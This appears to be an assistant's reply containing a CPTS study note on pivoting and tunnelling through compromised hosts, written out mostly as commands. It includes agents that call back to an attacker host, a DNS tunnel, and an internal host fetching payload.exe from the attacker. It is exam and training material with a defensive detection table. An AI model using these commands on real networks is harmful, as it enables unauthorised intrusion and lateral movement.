Here is the **"Best of Both Worlds"** version for your **Pivoting & Tunnelling** notes. I have preserved every command you provided and added the additional tools from your original vault structure (SSHuttle, socat, plink, netsh, DNSCat2, ptunnel-ng, rpivot, socks-over-RDP) to create the definitive pivoting reference.

---

```markdown
tags:
  - cpts
  - penetration-testing
  - pivoting
  - tunneling
  - port-forwarding
  - lateral-movement
  - internal-network
date: "2026-09-23"
status: complete
difficulty: advanced

# Pivoting, Tunneling & Port Forwarding

> [!ABSTRACT] Goal
> Use a compromised host as a pivot point to access internal network segments not reachable from your attack machine. Establish stable tunnels, re-enumerate internal hosts, and extend your attack surface deeper into the enterprise.

> [!CAUTION] The Golden Rule
> **⚠️ Always map the internal network of a compromised host BEFORE pivoting.** Run `ip route`, `arp -a`, and `netstat -rn` to identify accessible subnets. Blind pivoting wastes time and can trigger IDS alerts on segments you haven't scoped.

---

## 📋 Overview

Pivoting is the art of extending your reach from a compromised host into internal networks that are not directly routable from your attack machine. The key distinction is between **Layer 3 tunnels** (VPN-like, all tools work natively) and **Layer 4 tunnels** (SOCKS proxies, require `proxychains` for most tools).

**Tool Selection Decision Matrix:**

| Scenario | Best Tool | Why |
|---|---|---|
| Full subnet access, all tools natively | **Ligolo-NG** | Layer 3 TUN interface, no proxychains needed |
| Quick SOCKS proxy, HTTP-friendly | **Chisel** | Single binary, works over HTTP/HTTPS, bypasses egress filters |
| SSH access already available | **SSH Tunneling** | No extra binaries needed, encrypted by default |
| Meterpreter session active | **Metasploit Autoroute** | Integrated with MSF, easy route management |
| Egress filtering blocks all but DNS | **DNSCat2** | Tunnels over DNS (port 53), extremely stealthy |
| Egress filtering blocks all but ICMP | **ptunnel-ng** | Tunnels over ICMP echo requests |
| Windows pivot, no SSH | **Plink / Netsh** | Native Windows tools, no upload needed |
| RDP access only | **Socks over RDP** | Leverages existing RDP channel |

---

## 🔍 Phase 1: Network Discovery on Pivot Host

### Linux Pivot Enumeration
```bash
# Identify interfaces, routes, and nearby hosts
ip addr
ip route
arp -a                         # ARP cache – reveals nearby hosts on same subnet
cat /etc/hosts                 # Internal hostnames (often reveals DCs, DBs)
netstat -rn                    # Routing table
netstat -tulnp                 # Listening services on pivot host
cat /etc/resolv.conf           # Internal DNS server (often the DC!)
```

### Windows Pivot Enumeration
```powershell
# Identify interfaces, routes, and nearby hosts
ipconfig /all
route print
arp -a
type C:\Windows\System32\drivers\etc\hosts
netstat -ano                   # Active connections with PIDs
Get-NetNeighbor                # PowerShell ARP equivalent
Resolve-DnsName <hostname>     # Internal DNS resolution
```

### Native Bash Ping & Port Sweeps (No Extra Tools)
> [!TIP] When you can't upload nmap or static binaries, use bash built-ins.
```bash
# Ping sweep through pivot (bash one-liner)
for i in $(seq 1 254); do ping -c 1 -W 1 192.168.2.$i > /dev/null && echo "Host 192.168.2.$i is up"; done

# TCP Port scan through pivot (no nmap available – uses /dev/tcp)
for port in 22 80 443 445 3389 8080; do
  (echo >/dev/tcp/192.168.2.1/$port) 2>/dev/null && echo "$port open"
done

# Subnet sweep with timeout (faster)
for i in $(seq 1 254); do
  timeout 1 bash -c "echo >/dev/tcp/192.168.2.$i/445" 2>/dev/null && echo "192.168.2.$i:445 OPEN" &
done; wait
```

---

## 🚇 Phase 2: Tunnel Establishment

### 🥇 Ligolo-NG (Recommended – Layer 3 VPN Tunnel)
> [!INFO] Concept
> Best choice for CPTS exams. Works like a VPN – creates a TUN interface on your attack machine. Nmap, Impacket, and ALL tools work natively without proxychains.

```bash
# ═══════════════════════════════════════════
# ATTACKER SETUP
# ═══════════════════════════════════════════

# 1. Create TUN interface
sudo ip tuntap add mode tun ligolo
sudo ip link set ligolo up

# 2. Start proxy server (listens for agent connections)
./proxy -selfcert -laddr 0.0.0.0:443
```
```powershell
# ═══════════════════════════════════════════
# PIVOT HOST (upload agent first)
# ═══════════════════════════════════════════

# Linux agent:
./agent -connect <ATTACKER-IP>:443 -ignore-cert

# Windows agent:
.\agent.exe -connect <ATTACKER-IP>:443 -ignore-cert
```
```bash
# ═══════════════════════════════════════════
# ATTACKER – In proxy terminal (after agent connects)
# ═══════════════════════════════════════════

# ligolo-ng » session                    # Select the connected session
# ligolo-ng » ifconfig                   # See pivot host interfaces/subnets
# ligolo-ng » start                      # Start the tunnel

# Add route to internal network (based on ifconfig output)
sudo ip route add 172.16.5.0/24 dev ligolo

# Now you can reach 172.16.5.x DIRECTLY from your machine!
nmap -sC -sV 172.16.5.5              # Works without proxychains!
impacket-psexec domain/user:pass@172.16.5.10   # Native tool access!

# Add listener for reverse shells from internal hosts
# ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
# Internal hosts connect to pivot:4444 → forwarded to attacker:4444
```

### 🥈 Chisel (Layer 4 – HTTP Tunnel with SOCKS5)
> [!INFO] Concept
> Single static binary. Tunnels over HTTP/HTTPS, making it excellent for bypassing egress firewalls. Creates a SOCKS5 proxy that requires `proxychains` for most tools.

```bash
# ═══════════════════════════════════════════
# ATTACKER – Start Chisel server
# ═══════════════════════════════════════════
chisel server -p 8080 --reverse

# ═══════════════════════════════════════════
# PIVOT HOST – Connect client
# ═══════════════════════════════════════════

# Option 1: Dynamic SOCKS5 proxy (use with proxychains)
./chisel client <ATTACKER-IP>:8080 R:socks

# Option 2: Forward specific internal port to attacker
./chisel client <ATTACKER-IP>:8080 R:3306:192.168.2.5:3306

# Option 3: Forward multiple ports
./chisel client <ATTACKER-IP>:8080 R:8080:192.168.2.5:80 R:3389:192.168.2.10:3389
```
```bash
# ═══════════════════════════════════════════
# USING THE CHISEL SOCKS PROXY
# ═══════════════════════════════════════════

# Configure /etc/proxychains4.conf:
# [ProxyList]
# socks5 127.0.0.1 1080

# Use proxychains with any tool
proxychains nmap -sT -Pn 192.168.2.5 -p 80,443,445
proxychains evil-winrm -i 192.168.2.10 -u admin -p pass
proxychains impacket-psexec domain/user:pass@192.168.2.5

# For specific forwarded port (no proxychains needed)
mysql -h 127.0.0.1 -P 3306 -u root -p    # Connects to internal 192.168.2.5:3306
```

### 🥉 SSH Tunneling (No Extra Binaries Needed)
```bash
# ═══════════════════════════════════════════
# LOCAL PORT FORWARD (Internal service → Attacker local port)
# ═══════════════════════════════════════════
# Makes 192.168.2.5:3306 available on attacker:3306
ssh -L 3306:192.168.2.5:3306 <user>@<pivot-IP>

# Multiple local forwards
ssh -L 3306:192.168.2.5:3306 -L 8080:192.168.2.5:80 <user>@<pivot-IP>

# ═══════════════════════════════════════════
# DYNAMIC SOCKS PROXY (Full subnet access via proxychains)
# ═══════════════════════════════════════════
ssh -D 1080 <user>@<pivot-IP>
# Then use: proxychains nmap -sT -Pn 192.168.2.0/24

# ═══════════════════════════════════════════
# REMOTE PORT FORWARD (Pivot → Attacker, for reverse shells)
# ═══════════════════════════════════════════
# Useful when pivot can't be reached directly (outbound-only firewall)
ssh -R 4444:127.0.0.1:4444 <user>@<ATTACKER-IP>
# Internal reverse shells connect to pivot:4444 → forwarded to attacker:4444

# ═══════════════════════════════════════════
# DOUBLE PIVOT (Chain through multiple compromised hosts)
# ═══════════════════════════════════════════
# Step 1: Forward pivot2's SSH to local:2222 via pivot1
ssh -L 2222:<pivot2-IP>:22 <user>@<pivot1-IP>

# Step 2: Through pivot2 to reach internal network
ssh -L 8080:192.168.3.5:80 -p 2222 <user>@127.0.0.1

# ═══════════════════════════════════════════
# MAINTAIN STABILITY (Prevent timeout/disconnect)
# ═══════════════════════════════════════════
ssh -o ServerAliveInterval=60 -o ServerAliveCountMax=3 <user>@<pivot-IP>
```

### Metasploit Pivoting (Autoroute + SOCKS)
```bash
# After getting a Meterpreter session on pivot host:

# Method 1: Autoroute post module (easiest)
# meterpreter> run post/multi/manage/autoroute SUBNET=192.168.2.0/24 NETMASK=255.255.255.0

# Method 2: Manual route + SOCKS proxy
# msf> use auxiliary/server/socks_proxy
# msf> set SRVPORT 1080
# msf> set VERSION 5
# msf> run -j
# msf> route add 192.168.2.0/24 <session-id>

# Verify routes
# msf> route print

# Use proxychains with any external tool
proxychains nmap -sT -Pn 192.168.2.5
proxychains impacket-wmiexec domain/user:pass@192.168.2.5
```

### SSHuttle (VPN-like over SSH – Linux only)
> [!TIP] SSHuttle creates a transparent proxy that routes traffic like a VPN. No proxychains needed! But it requires Python on the pivot and only works over SSH.
```bash
# Transparent proxy (no proxychains needed for TCP)
sshuttle -r <user>@<pivot-IP> 192.168.2.0/24

# Multiple subnets + DNS forwarding
sshuttle -r <user>@<pivot-IP> 192.168.2.0/24 10.10.10.0/24 --dns

# With specific SSH key
sshuttle -r <user>@<pivot-IP> --ssh-cmd "ssh -i /path/to/key" 192.168.2.0/24

# Verbose mode (debugging)
sshuttle -vr <user>@<pivot-IP> 192.168.2.0/24
```

### Socat Redirection (Port Forwarding on Pivot)
```bash
# Forward a local port on the pivot to an internal host
# (Useful when you have a shell on pivot but no SSH)
socat TCP-LISTEN:8080,fork,reuseaddr TCP:192.168.2.5:80

# Then from attacker:
curl http://<pivot-IP>:8080    # Reaches internal 192.168.2.5:80

# Chain: Forward RDP from internal to pivot
socat TCP-LISTEN:3389,fork TCP:192.168.2.10:3389
# Then: xfreerdp /v:<pivot-IP> /u:admin /p:pass
```

### Plink (Windows SSH Pivoting)
```cmd
# Plink is PuTTY's SSH client – useful when SSH is available on Windows pivot
# Remote forward: expose attacker's listener through the pivot
plink.exe -ssh -R 4444:127.0.0.1:4444 <user>@<ATTACKER-IP> -pw <password>

# Local forward: bring internal service to pivot's localhost
plink.exe -ssh -L 3306:192.168.2.5:3306 <user>@<pivot2-IP> -pw <password>

# Dynamic SOCKS proxy
plink.exe -ssh -D 1080 <user>@<pivot-IP> -pw <password>
```

### Netsh (Windows Native Port Forwarding)
> [!INFO] No binaries needed! `netsh` is built into every Windows machine. Perfect for when you can't upload tools.
```cmd
# Enable port forwarding (requires admin on pivot)
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=192.168.2.5

# List all port forwards
netsh interface portproxy show all

# Remove a port forward
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0

# Enable routing (if pivot has multiple interfaces)
netsh interface ipv4 set interface "Ethernet0" forwarding=enabled
```

### DNSCat2 (DNS Tunneling – Extreme Egress Filtering)
```bash
# ATTACKER – Start DNSCat2 server
ruby ./dnscat2-server --domain tunnel.attacker.com --dns host=0.0.0.0,port=53

# PIVOT HOST – Connect agent (tunnels ALL traffic over DNS queries)
./dnscat2-client --dns server=<ATTACKER-IP>,port=53,domain=tunnel.attacker.com

# In dnscat2 server console:
# > window -i 1        # Interact with session
# > listen 127.0.0.1 4444 192.168.2.5:445    # Port forward through DNS tunnel
```

### ptunnel-ng (ICMP Tunneling)
```bash
# ATTACKER – Start ptunnel server
sudo ./ptunnel-ng

# PIVOT HOST – Connect through ICMP
sudo ./ptunnel-ng -p <ATTACKER-IP> -l 1080 -r 192.168.2.5 -R 22

# Creates local SOCKS on pivot:1080 forwarding to internal 192.168.2.5:22
ssh -o ProxyCommand='nc -x 127.0.0.1:1080 %h %p' user@192.168.2.5
```

### rpivot (Reverse SOCKS over HTTP)
```bash
# ATTACKER – Start rpivot server
python server.py --proxy-port 1080 --server-port 9999 --server-ip 0.0.0.0

# PIVOT HOST – Connect client (outbound HTTP only)
python client.py --server-ip <ATTACKER-IP> --server-port 9999

# SOCKS proxy available on attacker:1080
proxychains nmap -sT -Pn 192.168.2.0/24
```

### Socks over RDP (Windows – When Only RDP is Available)
```cmd
# On the Windows pivot (via RDP session):
# 1. Upload socks.exe or use built-in:
netsh interface portproxy add v4tov4 listenport=1080 listenaddress=0.0.0.0 connectport=1080 connectaddress=127.0.0.1

# 2. Run a SOCKS server (e.g., reGeorg, Neo-reGeorg, or SocksOverRDP)
# On attacker, connect SOCKS proxy to <pivot-IP>:1080
```

---

## 🔄 Phase 3: Working Through the Tunnel

### Proxychains Configuration
```bash
# /etc/proxychains4.conf – Essential settings for CPTS
[ProxyList]
# Choose ONE based on your tunnel:
socks5 127.0.0.1 1080      # Chisel / SSH -D / Metasploit
# socks4 127.0.0.1 1080    # Older tools
# http 127.0.0.1 8080      # HTTP-only tunnels

# Critical settings (add at top of file):
strict_chain
proxy_dns                        # Route DNS through proxy (prevents leaks)
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000
```

### Post-Pivot Re-Enumeration Checklist
> [!CHECK] After establishing pivot access, repeat ALL enumeration against internal hosts:
```bash
# Host discovery on new subnet
proxychains nmap -sn 192.168.2.0/24

# Full port scan on discovered hosts
proxychains nmap -sT -Pn -p- 192.168.2.5

# Service enumeration
proxychains nmap -sT -Pn -sC -sV -p <ports> 192.168.2.5

# AD Detection (port 88, 389, 445 on same host = Domain Controller)
proxychains nmap -sT -Pn -p 88,389,445,636,3268 192.168.2.0/24

# Internal web apps
proxychains nmap -sT -Pn -p 8080,8443,8888,9090 192.168.2.0/24

# Management interfaces (IPMI, iDRAC)
proxychains nmap -sU -Pn -p 623 192.168.2.0/24

# SNMP across subnet
proxychains nmap -sU -Pn -p 161 --script snmp-info 192.168.2.0/24
```

### Transferring Tools to Internal Hosts
```bash
# If Ligolo-NG: Use listener_add to receive reverse shells
# ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444

# If Chisel/SSH: Use the tunnel to serve files
python3 -m http.server 8000    # On attacker
# From internal host: curl http://<ATTACKER-IP>:8000/payload.exe -o payload.exe

# If no tunnel: Base64 encode and paste through shell
base64 -w0 payload.exe | xclip    # Copy
certutil -decode payload.b64 payload.exe    # Paste and decode on Windows
```

---

## 🧠 Phase 4: Post-Exploitation & Cleanup

### Verifying Tunnel Stability
```bash
# Check if tunnel is alive
ping -c 3 192.168.2.1                    # Through Ligolo (Layer 3)
proxychains curl -s http://192.168.2.5   # Through Chisel/SSH (Layer 4)

# Monitor tunnel health
watch -n 5 'ip route show dev ligolo'    # Ligolo route check
ss -tlnp | grep 1080                     # SOCKS proxy listener check
```

### Cleanup (Critical for Stealth & Exam Stability)
> [!WARNING] Leaving tunnels open is a massive detection risk and can crash your attack machine.
```bash
# Remove Ligolo routes
sudo ip route del 172.16.5.0/24 dev ligolo
sudo ip link set ligolo down
sudo ip tuntap del mode tun ligolo

# Kill SSH tunnels
pkill -f "ssh -D 1080"
pkill -f "ssh -L"
pkill -f "ssh -R"

# Kill Chisel/Socat
pkill chisel
pkill socat

# Remove Netsh port forwards (on Windows pivot)
netsh interface portproxy reset

# Remove SSHuttle
pkill sshuttle

# Reset proxychains (comment out proxy lines)
# sed -i 's/^socks5/# socks5/' /etc/proxychains4.conf
```

---

## 🗺️ Exam Mental Model

```text
Pivoting Decision Tree
 ├── Step 1: Map the pivot host
 │    └── ip route / arp -a / netstat ➔ Identify internal subnets
 ├── Step 2: Choose tunnel type
 │    ├── Can I upload binaries? ➔ YES ➔ Ligolo-NG (best) or Chisel
 │    ├── Do I have SSH access? ➔ YES ➔ SSH -D (SOCKS) or SSHuttle
 │    ├── Is it Windows with no upload? ➔ Netsh portproxy / Plink
 │    ├── Is egress filtering extreme? ➔ DNSCat2 (DNS) or ptunnel-ng (ICMP)
 │    └── Do I have Meterpreter? ➔ Autoroute + socks_proxy
 └── Step 3: Re-enumerate internal network
      ├── Host discovery ➔ Port scan ➔ Service enum
      ├── AD detection (88/389/445) ➔ Switch to AD attack methodology
      └── Repeat until Domain Admin / objective reached
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Network/EDR) | Mitigation |
|---|---|---|
| **Ligolo/Chisel Tunnels** | Unusual outbound connections to port 443/8080, TUN interface creation, unexpected routing changes. | Monitor for unauthorized TUN/TAP interfaces, restrict outbound connections to known-good destinations, use EDR to flag tunnel binaries. |
| **SSH Tunneling** | SSH connections with `-D`, `-L`, or `-R` flags in process listings, unusual port forwards. | Restrict SSH to jump hosts only, disable TCP forwarding in `sshd_config` (`AllowTcpForwarding no`), use SSH certificates with limited principals. |
| **Netsh Portproxy** | Event ID 4688 (netsh.exe execution with `portproxy` arguments). | Monitor for `netsh interface portproxy` commands via Sysmon/EDR, restrict admin access. |
| **DNS/ICMP Tunnels** | Abnormally large DNS queries, high ICMP packet volume, unusual DNS query patterns. | Implement DNS query size limits, rate-limit ICMP, use DNS firewalls, monitor for base64-encoded DNS payloads. |
| **Proxychains Usage** | Nmap SYN scans appearing from unexpected internal hosts, SMB connections from non-standard sources. | Network segmentation, micro-segmentation, zero-trust architecture, monitor lateral movement patterns. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Ligolo-NG is King for CPTS:** It creates a real Layer 3 TUN interface. No proxychains, no `-sT` flags, no headaches. Nmap, Impacket, evil-winrm — everything works natively. Use it whenever possible.
> 2. **Always Re-Enumerate:** Pivoting into a new subnet is like starting a NEW engagement. Run full host discovery, port scans, and service enumeration on every new segment you reach. The internal network is often far more vulnerable than the external perimeter.
> 3. **Netsh is the Windows MVP:** When you have a Windows shell but can't upload binaries, `netsh interface portproxy` gives you instant port forwarding with zero file drops. It's built-in, signed by Microsoft, and rarely flagged by AV.
> 4. **Clean Up Your Routes:** Leaving orphaned TUN interfaces, SSH tunnels, or netsh forwards will crash your attack machine on reboot and alert defenders. Always clean up before moving to the next pivot.
> 5. **Proxychains Has Limits:** UDP-based tools (like `nmap -sU`) and some raw socket tools will NOT work through SOCKS proxies. For UDP enumeration through a tunnel, you need Ligolo-NG (Layer 3) or a tool-specific workaround.

---

## 🔗 Related Topics
- [[Initial Enumeration & Scanning]]
- [[Service Enumeration & Exploitation]]
- [[Active Directory Enumeration]]
- [[Windows Privilege Escalation]]
- [[File Transfers]]

---

## 🧪 Practice
- [ ] Set up a full Ligolo-NG tunnel between your attack machine and a compromised VM, then run `nmap` against the internal subnet without proxychains.
- [ ] Establish a Chisel SOCKS5 proxy, configure `proxychains4.conf`, and successfully run `evil-winrm` against an internal Windows host.
- [ ] Create a double SSH pivot: Attacker → Pivot1 → Pivot2 → Internal Target, and verify connectivity at each hop.
- [ ] Use `netsh interface portproxy` on a Windows VM to forward an internal RDP port to the pivot's external interface, then connect with `xfreerdp`.
- [ ] Set up SSHuttle to transparently route traffic to an internal subnet, then verify with `curl` that no proxychains are needed.
- [ ] Practice cleanup: establish 3 different tunnels simultaneously, then cleanly tear them all down without leaving orphaned routes or processes.
```